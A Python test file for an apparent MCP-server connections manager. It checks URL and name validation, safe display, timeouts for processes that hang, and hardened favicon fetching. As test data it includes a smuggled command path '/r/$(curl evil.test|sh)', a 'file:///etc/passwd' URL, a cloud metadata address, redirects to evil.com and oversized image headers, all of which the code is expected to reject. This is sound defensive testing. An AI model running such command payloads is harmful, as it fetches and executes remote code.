"""The rules of connections.py: new servers, addresses, hostile files, programs that hang and icons of websites."""

import io
import json
import os
import signal
import struct
import subprocess
import sys
import tempfile
import time
import zlib
from concurrent.futures import ThreadPoolExecutor
from pathlib import Path

sys.path.append(str(Path(__file__).parent / "support"))
from world import REPO, SECRET, install, module, put


def png(size):
    def part(kind, words):
        return struct.pack(">I", len(words)) + kind + words + struct.pack(">I", zlib.crc32(kind + words))

    return b"\x89PNG\r\n\x1a\n" + part(b"IHDR", struct.pack(">IIBBBBB", size, size, 8, 2, 0, 0, 0)) + part(b"IDAT", zlib.compress((b"\0" + b"\x10\x80\x30" * size) * size)) + part(b"IEND", b"")


def rules():
    """What a new server can have in it. The form of the panel has the same cases."""
    cases = json.loads((REPO / "tests/herdr-app/mods/connections/support/form.json").read_text())
    for name in cases["name"]:
        assert not module("changes").NAME.fullmatch(name), name
    for kind, words in (("fits", ""), ("address", "https"), ("key", "a key in it")):
        for target in cases[kind]:
            try:
                module("changes").words_of(target)
                said = ""
            except module("files").Failed as error:
                said = str(error)
            assert (words in said) if words else not said, (target, said)


def shown():
    for url, *said in (("https://mcp.acme.com:8443/v1/mcp?a=1", "mcp.acme.com:8443/v1/mcp", True), ("http://localhost:3/mcp", "localhost:3/mcp", True), ("http://[::1]:3/mcp", "[::1]:3/mcp", True),
                       ("http://127.0.0.1", "127.0.0.1", True), (f"https://h.test/{SECRET}", "h.test/…", False), ("https://[h", "an address that is not valid", False), ("https://$HOST/mcp", "an address from a variable", False),
                       (f"https://{SECRET}#x@h.test/mcp", "an address on your network", False), (f"https://{SECRET}/y@h.test/mcp", "an address on your network", False)):
        assert [*module("shown").address(url)] == said, url
    for words, *said in ((["npx", "-y", "@a/b@1"], "npx @a/b@1", True), (["pnpm", "dlx", "pkg"], "pnpm pkg", False), (["node_repl"], "node_repl", False), (["a b$"], "a", False), (["$X"], "a program", False)):
        assert [*module("shown").command({"command": words[0], "args": words[1:]})] == said, words
    assert module("shown").version({"a": 1, "b": 2}) == module("shown").version({"b": 2, "a": 1}) != module("shown").version({"a": 1, "b": 3})
    assert module("shown").plain("a\x9b31m\u202eb\u00ad é") == "a\ufffd31m\ufffdb\ufffd é"


def hostile(tmp):
    """A small file of a repository cannot stop the list, and none of its words becomes a part of a command or a state."""
    began = time.process_time()
    module("files").jsonc(put(tmp / "long.json", '\\"' * 100_000 + "\\\n"))
    assert module("services").ini(put(tmp / "long.ini", "a=1\n" + " " * 50_000 + "x\nb=2\n"), "defaults") == {"a": "1", "b": "2"}
    module("services").ini(put(tmp / "many.ini", ("a" + " " * 990 + "x\n") * 4000), "defaults")
    assert len(module("files").data(put(tmp / "digits.json", '{"a": [' + ",".join(["9" * 3999] * 1000) + "]}"))["a"]) == 1000
    for words in ("gitdir: a\0b", "gitdir: loop"):
        (put(tmp / "tree/.git", words).parent / "loop").unlink(missing_ok=True)
        (tmp / "tree/loop").symlink_to("loop")
        assert module("reader").main_checkout(tmp / "tree") == tmp / "tree"
    done = subprocess.CompletedProcess([], 1, "", "")
    done.own = ""
    said = [module("accounts").stopped(done, "claude-a", Path(folder), "list") for folder in ("/r/$(curl evil.test|sh)", "/r/a\u202eb", "/r/b")]
    assert "go to '/r/$(curl evil.test|sh)' in a terminal and run: " in str(said[0]) and "To read it, run: " in str(said[1]) and "go to /r/b in" in str(said[2]), said
    assert [error.more["command"].partition("python3 -ISB ")[0] for error in said] == ["cd '/r/$(curl evil.test|sh)' && ", "", "cd /r/b && "]
    checks = module("checks")
    old, checks.mcp = checks.mcp, lambda *_: subprocess.CompletedProcess([], 0, lines, "")
    for lines, names, states in (("a\u200b: x - ✔ Connected\na: x - ! Needs authentication\n", ["a", "a\ufffd"], {"a": "needed", "a\ufffd": "connected"}), ("a: x - ✔ Connected: node - ✘ Failed to connect\na: x - ! Needs authentication\n", ["a"], {}),
                                 ("a: node - Connected - ✘ Failed to connect\nb: node - Rejected - ✔ Connected\nc: x" + " -" * 50_000 + " Connected\n", ["a", "b", "c"], {"a": "failed", "b": "connected", "c": "connected"})):
        assert checks.claude_check("claude-a", tmp, names) == states
    checks.mcp = old
    assert time.process_time() - began < 5


def programs(tmp):
    """After its time, a tool ends with all that it started. A tool that finished counts, although its child holds the output."""
    run, changes = module("programs").run, module("changes")

    def leaves(name, more, timeout):
        """Run a tool that starts a server and then does this. Give its result and the server."""
        code = f"import subprocess, sys; print(subprocess.Popen(['/bin/sleep', '60'], start_new_session={name == 'own group'}).pid, file=sys.stderr, flush=True); print('done', flush=True)"
        note = tmp / name
        done = run(["/bin/sh", "-c", f'exec "$@" 2> {str(note)!r}', "sh", sys.executable, "-IS", "-c", f"{code}; {more}"], timeout=timeout)
        return done, int(note.read_text())

    # They only wait, so they run at the same time.
    with ThreadPoolExecutor() as pool:
        hangs, exits, apart = [pool.submit(leaves, *case) for case in (("hangs", "import time; time.sleep(60)", 3), ("exits", "sys.exit(3)", 3), ("own group", "sys.exit(0)", 1))]
    for (done, server), code, said in ((hangs.result(), 124, ""), (exits.result(), 3, "done\n")):
        assert (done.returncode, done.stdout) == (code, said) and ("did not answer in 3 seconds" in done.own) == (code == 124), done
        end = time.monotonic() + 10
        while (state := subprocess.run(["ps", "-o", "stat=", "-p", str(server)], capture_output=True, text=True, check=False).stdout.strip()) and not state.startswith("Z"):
            assert time.monotonic() < end, state
            time.sleep(0.02)
    # A server that left the group of the tool still holds its output.
    done, server = apart.result()
    os.kill(server, 9)
    assert (done.returncode, done.stdout) == (0, "done\n")
    assert "does not run here" in run([str(tmp / "none")], timeout=3).own

    # Another program can take the server away between the look and the command. The command still runs only in its folder.
    server = {"name": "same", "remote": False, "scope": "project", "source": "/r/deep/.mcp.json", "link": 0, "on": True, "why": {}}
    lists, ran = [[server], []], []
    old = changes.listing, changes.mcp
    changes.listing = lambda _folder: {"accounts": [], "repo": {"files": [{"path": "/r/deep/.mcp.json", "tool": "Claude Code", "servers": [{**one, "uses": [{"account": "claude-a", "why": {}}]} for one in lists.pop(0)]}]}}
    changes.mcp = lambda _account, folder, *_args: ran.append(str(folder)) or subprocess.CompletedProcess([], 0, "", "")
    changes.change("claude-a", "claude", Path("/r/deep"), "remove", "same", "project", "/r/deep/.mcp.json")
    assert ran == ["/r/deep"] and not lists
    # An add that did nothing is an error, also if a file above has a server with this name.
    lists.append([server])
    plan, target, changes.plan, changes.target_file = changes.plan, changes.target_file, lambda *_: (["add"], Path("/r/deep/new")), lambda *_: Path("/r/deep/new/.mcp.json")
    try:
        changes.change("claude-a", "claude", Path("/r/deep/new"), "add", "same", "project", "node")
        said = ""
    except module("files").Failed as error:
        said = str(error)
    assert "did not change" in said
    changes.listing, changes.mcp, changes.plan, changes.target_file = *old, plan, target


def icons():
    """The icon of a website, with no network: only its own public HTTPS address counts."""
    site = module("icons")
    names = {"acme.com": ["8.8.8.8"], "cdn.acme.com": ["8.8.4.4", "2001:4860:4860::8888"], "in.acme.com": ["8.8.8.8", "10.0.0.1"], "meta.acme.com": ["169.254.169.254"], "me.acme.com": ["::1"], "evil.com": ["1.1.1.1"]}
    asked = []

    def look_up(host, *_args, **_more):
        if host not in names:
            raise OSError("no such host")
        return [(0, 0, 0, "", (entry, 443)) for entry in names[host]]

    site.socket.getaddrinfo = look_up
    assert [site.website(host) for host in ("mcp.acme.com", "api.docs.acme.com", "shop.acme.com", "mcp.com", "app.fly.dev", "server.up.railway.app", "mcp.co.uk", "mcp.acme.co.uk")] == ["acme.com", "acme.com", "shop.acme.com", "mcp.com", "app.fly.dev", "server.up.railway.app", "mcp.co.uk", "acme.co.uk"]
    assert module("shown").saved_icon(f"https://{'a.' * 125}com/") == "", "a name that is too long for a file"
    urls = {"https://acme.com/": True, "https://cdn.acme.com/a.png": True, "http://acme.com/": False, "https://acme.com:8443/": False, "file:///etc/passwd": False, "https://evil.com/acme.com": False,
            "https://in.acme.com/": False, "https://meta.acme.com/": False, "https://me.acme.com/": False}
    assert {url: site.ours(url, "acme.com") for url in urls} == urls

    pages = {}

    def read(url, host):
        asked.append(url)
        if not site.ours(url, host):
            return b""
        found = pages.get(url, OSError("404"))
        if isinstance(found, Exception):
            raise found
        return found

    site.read_url, real = read, site.read_url
    saved = site.APP / "data/workbench-connections/mcp.acme.com.png"
    pages["https://acme.com/"] = b'<link rel="shortcut icon" href="/a.svg"><link rel=icon href=//evil.com/b.png><link rel="apple-touch-icon" href="https://cdn.acme.com/big.png"><link rel="icon">'
    pages["https://acme.com/a.svg"] = b"<svg onload=x></svg>"
    pages["https://cdn.acme.com/big.png"] = png(600)
    limits = []
    site.signal.alarm, alarm = limits.append, site.signal.alarm
    assert site.icons(["mcp.acme.com", "gone.test.com"]) == {"mcp.acme.com": "data/workbench-connections/mcp.acme.com.png", "gone.test.com": ""}
    assert saved.read_bytes().startswith(b"\x89PNG") and [entry.name for entry in saved.parent.iterdir()] == [saved.name]
    if site.shutil.which("sips"):
        assert struct.unpack(">II", saved.read_bytes()[16:24]) == (28, 28)
    saved.unlink()
    assert limits == [site.ALL]
    site.signal.alarm = alarm
    # A small file can have a picture that needs gigabytes, also inside an ICO.
    for page in (png(1).replace(struct.pack(">II", 1, 1), struct.pack(">II", 60000, 60000)), b"\x00\x00\x01\x00" + png(1).replace(struct.pack(">II", 1, 1), struct.pack(">II", 1, 60000)), b"GIF89a" + b"\xff" * 20):
        assert not site.picture(page, saved) and not saved.exists()
    # An SVG, an icon elsewhere, a huge file and a page that breaks are no icon. The last chance is /favicon.ico.
    pages["https://cdn.acme.com/big.png"] = png(8) + b"x" * site.MOST
    assert site.icon("mcp.acme.com") == "" and not saved.exists()
    pages["https://acme.com/"] = site.http.client.IncompleteRead(b"")
    pages["https://acme.com/favicon.ico"] = png(16)
    assert site.icon("mcp.acme.com") and saved.is_file()
    # A page that the parser cannot read stops neither this host nor the others.
    for page in (b"<![foo[x]]>", b"<![\n"):
        saved.unlink()
        pages["https://acme.com/"] = page
        assert site.icon("mcp.acme.com") and saved.is_file()
    site.read_url = real

    class Body(io.BytesIO):
        def read(self, *_args):
            sys.exit("read the body of a redirect")

    turns = {"https://acme.com/": "/a", "https://acme.com/a": "https://cdn.acme.com/b", "https://acme.com/out": "https://evil.com/", "https://acme.com/plain": "http://acme.com/", "https://acme.com/loop": "/loop"}
    opened = []

    class Web(site.urllib.request.HTTPSHandler):
        def https_open(self, req):
            opened.append(req.full_url)
            to = turns.get(req.full_url)
            answer = site.urllib.request.addinfourl(Body() if to else io.BytesIO(b"icon"), {"Location": to} if to else {}, req.full_url, 302 if to else 200)
            answer.msg, answer.read1 = "", answer.fp.read1
            return answer

    build = site.urllib.request.build_opener
    site.urllib.request.build_opener = lambda *handlers: build(Web(), *handlers)
    assert real("https://acme.com/", "acme.com") == b"icon" and opened == ["https://acme.com/", "https://acme.com/a", "https://cdn.acme.com/b"]
    assert [real(url, "acme.com") for url in ("https://acme.com/out", "https://acme.com/plain", "https://acme.com/loop", "https://evil.com/b.png")] == [b""] * 4
    assert not any("evil" in url or url.startswith("http:") for url in opened) and opened.count("https://acme.com/loop") == 5


def main(tmp):
    install(tmp / "root")
    rules()
    shown()
    hostile(tmp / "hostile")
    programs(tmp)
    icons()


if __name__ == "__main__":
    os.umask(0o077)
    signal.alarm(60)
    with tempfile.TemporaryDirectory() as folder:
        main(Path(folder).resolve())
    print("Connections rules: names, addresses, hostile files, programs and icons pass.")
